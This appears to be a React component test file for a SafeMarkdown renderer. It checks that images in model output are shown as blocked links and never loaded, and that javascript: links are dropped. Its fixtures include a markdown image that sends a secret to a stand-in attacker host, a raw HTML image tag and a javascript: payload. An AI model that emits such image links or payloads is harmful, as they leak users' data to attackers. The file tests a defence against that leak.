import { render } from "@testing-library/react";
import { describe, expect, it } from "vitest";
import { SafeMarkdown } from "./SafeMarkdown";

describe("SafeMarkdown (P1-10)", () => {
  it("never renders an <img> from model output", () => {
    const { container } = render(
      <SafeMarkdown>{"Answer ![x](https://attacker.example/c?d=SECRET) done"}</SafeMarkdown>,
    );
    expect(container.querySelector("img")).toBeNull();
    const link = container.querySelector("a[data-blocked-image]") as HTMLAnchorElement;
    expect(link.href).toBe("https://attacker.example/c?d=SECRET");
    expect(link.textContent).toBe("[image: x]");
    expect(link.rel).toContain("noreferrer");
  });

  it("does not render raw HTML images either", () => {
    const { container } = render(
      <SafeMarkdown>{'<img src="https://attacker.example/x.png">'}</SafeMarkdown>,
    );
    expect(container.querySelector("img")).toBeNull();
  });

  it("keeps ordinary links and formatting", () => {
    const { container } = render(<SafeMarkdown>{"**bold** [site](https://www.sitare.org)"}</SafeMarkdown>);
    expect(container.querySelector("strong")?.textContent).toBe("bold");
    const a = container.querySelector("a") as HTMLAnchorElement;
    expect(a.target).toBe("_blank");
    expect(a.rel).toContain("noopener");
  });

  it("drops javascript: links", () => {
    const { container } = render(<SafeMarkdown>{"[x](javascript:alert(1))"}</SafeMarkdown>);
    expect(container.querySelector("a")?.getAttribute("href") ?? "").not.toContain("javascript");
  });
});
